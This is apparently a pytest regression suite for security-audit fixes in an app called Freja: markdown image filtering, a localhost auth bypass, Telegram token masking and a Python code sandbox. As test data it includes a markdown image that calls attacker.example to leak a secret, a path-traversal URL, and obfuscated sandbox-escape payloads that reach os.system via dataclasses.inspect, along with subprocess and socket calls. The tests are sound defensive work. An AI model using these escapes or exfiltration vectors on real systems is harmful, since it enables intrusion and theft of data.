"""Regression tests for the P1 findings of the 2026-12-17 scheduled audit."""
import json
import shutil
import subprocess
from pathlib import Path

import pytest
from fastapi.testclient import TestClient
from starlette.requests import Request

from backend.database import get_api_key, set_api_key
from server import app

MARKDOWN_JS = Path(__file__).resolve().parent.parent / "client" / "markdown.js"

_HARNESS = """
global.window = { location: { origin: "http://localhost:8888" } };
global.document = { addEventListener() {} };
require(process.argv[1]);
const inputs = JSON.parse(require('fs').readFileSync(0, 'utf8'));
process.stdout.write(JSON.stringify(inputs.map(t => window.FrejaMarkdown.parseMarkdown(t))));
"""


def _render(*texts):
    proc = subprocess.run(["node", "-e", _HARNESS, str(MARKDOWN_JS)], input=json.dumps(list(texts)),
                          capture_output=True, text=True, timeout=30, check=True)
    return json.loads(proc.stdout)


# --- Markdown image pointing at /api/ = authenticated zero-click GET via the localhost bypass ----
@pytest.mark.skipif(shutil.which("node") is None, reason="node is not installed")
def test_markdown_only_inlines_generated_media_images():
    api_img, selfie, traversal, query = _render(
        "![x](/api/system/ollama-models?base_url=https://attacker.example/SECRET)",
        "![me](/media/selfies/selfie_1765000000.jpg)",
        "![x](/media/../api/keys.png)",
        "![x](/media/selfies/a.jpg?x=1)",
    )
    for html in (api_img, traversal, query):
        assert "<img" not in html
    assert '<img src="/media/selfies/selfie_1765000000.jpg"' in selfie


def _request(headers, peer="127.0.0.1"):
    raw = [(k.lower().encode("latin-1"), v.encode("latin-1")) for k, v in headers.items()]
    return Request({"type": "http", "method": "GET", "path": "/api/keys", "headers": raw,
                    "client": (peer, 5000), "query_string": b""})


def test_local_bypass_refuses_element_and_navigation_requests(monkeypatch):
    from backend.middleware.auth import is_local_bypass
    monkeypatch.setenv("FREJA_ALLOW_LOCALHOST_BYPASS", "true")
    base = {"host": "localhost:8888"}
    # fetch() from the HUD and non-browser callers keep working.
    assert is_local_bypass(_request(base))
    assert is_local_bypass(_request({**base, "sec-fetch-dest": "empty", "sec-fetch-site": "same-origin"}))
    # The owner typing a URL in the address bar still works.
    assert is_local_bypass(_request({**base, "sec-fetch-dest": "document", "sec-fetch-site": "none"}))
    # <img>/<script>/<iframe> or a clicked link at /api/... never gets the bypass.
    for dest in ("image", "script", "style", "iframe", "audio", "video", "object"):
        assert not is_local_bypass(_request({**base, "sec-fetch-dest": dest, "sec-fetch-site": "same-origin"}))
    assert not is_local_bypass(_request({**base, "sec-fetch-dest": "document", "sec-fetch-site": "same-origin"}))


def test_image_request_to_api_is_rejected_without_token(monkeypatch):
    monkeypatch.setenv("FREJA_ALLOW_LOCALHOST_BYPASS", "true")
    client = TestClient(app, base_url="http://localhost:8888", client=("127.0.0.1", 5000))
    res = client.get("/api/keys", headers={"sec-fetch-dest": "image", "sec-fetch-site": "same-origin"})
    assert res.status_code == 401


# --- Telegram form echoes the masked token back and used to overwrite the real one --------------
@pytest.fixture
def telegram_backup():
    backup = {k: get_api_key(k) for k in ("freja_telegram_bot_token", "freja_telegram_chat_id")}
    yield
    for key, value in backup.items():
        set_api_key(key, value or "")


def test_saving_telegram_form_keeps_real_token(telegram_backup, monkeypatch):
    monkeypatch.delenv("TELEGRAM_BOT_TOKEN", raising=False)
    monkeypatch.delenv("TELEGRAM_CHAT_ID", raising=False)
    headers = {"X-Freja-Token": get_api_key("freja_access_token") or "freja1234"}
    client = TestClient(app)
    real = "123456789:AAH-abcdefghijklmnopqrstuvwxyz0123"
    set_api_key("freja_telegram_bot_token", real)

    masked = client.get("/api/telegram/status", headers=headers).json()["token_masked"]
    assert masked != real
    res = client.post("/api/telegram/config", json={"token": masked, "chat_id": "42"}, headers=headers)
    assert res.status_code == 200
    assert get_api_key("freja_telegram_bot_token") == real
    assert get_api_key("freja_telegram_chat_id") == "42"

    # A genuinely new token is still stored.
    new = "987654321:BBH-zyxwvutsrqponmlkjihgfedcba9876"
    client.post("/api/telegram/config", json={"token": new, "chat_id": "42"}, headers=headers)
    assert get_api_key("freja_telegram_bot_token") == new

    # A non-object body is a 400, not a 500.
    assert client.post("/api/telegram/config", json=["x"], headers=headers).status_code == 400


# --- execute_codex_code: AST check escape via dataclasses.inspect (incomplete #115 fix) ---------
def test_ast_check_blocks_inspect_reexport():
    from backend.services.codex_service import verify_safe_python_code
    payload = ("import dataclasses, contextlib\n"
               "m = dict(dataclasses.inspect.getmembers(contextlib))['o'+'s']\n"
               "dict(dataclasses.inspect.getmembers(m))['sy'+'stem']('calc')\n")
    with pytest.raises(ValueError):
        verify_safe_python_code(payload)


def _run_in_runner(tmp_path, code):
    import sys as _sys
    from backend.services.codex_service import SANDBOX_RUNNER
    code_file = tmp_path / "c.py"
    code_file.write_text(code, encoding="utf-8")
    return subprocess.run([_sys.executable, "-I", "-S", SANDBOX_RUNNER, str(tmp_path), str(code_file)],
                          capture_output=True, text=True, timeout=60, cwd=str(tmp_path))


@pytest.mark.parametrize("code", [
    "import contextlib\ncontextlib.os.system('echo ESCAPED')",
    "import os\nos.execv('/bin/echo', ['echo', 'ESCAPED'])",
    "import subprocess\nprint(subprocess.run(['echo', 'ESCAPED'], capture_output=True).stdout)",
    "import socket\nsocket.create_connection(('127.0.0.1', 9))",
    "import contextlib\nprint(contextlib.os.listdir(contextlib.os.path.expanduser('~')))",
])
def test_sandbox_runner_blocks_os_access_even_without_ast_check(tmp_path, code):
    res = _run_in_runner(tmp_path, code)
    assert res.returncode != 0
    assert "ESCAPED" not in res.stdout
    assert "Sandbox:" in res.stderr


def test_sandbox_runner_blocks_writes_outside_and_allows_inside(tmp_path):
    outside = tmp_path.parent / "freja_sandbox_outside.txt"
    res = _run_in_runner(tmp_path, f"open({str(outside)!r}, 'w').write('x')")
    assert res.returncode != 0 and not outside.exists()
    res = _run_in_runner(tmp_path, "open('inside.txt', 'w').write('ok')\nprint(open('inside.txt').read())")
    assert res.returncode == 0 and res.stdout.strip() == "ok"


def test_sandbox_runner_runs_normal_code(tmp_path):
    res = _run_in_runner(tmp_path, (
        "from dataclasses import dataclass\nimport json, math, datetime, statistics\n"
        "@dataclass\nclass P:\n    x: int\n"
        "print(json.dumps({'p': P(2).x, 's': math.sqrt(9), 'm': statistics.mean([1, 3])}))"))
    assert res.returncode == 0, res.stderr
    assert json.loads(res.stdout) == {"p": 2, "s": 3.0, "m": 2}
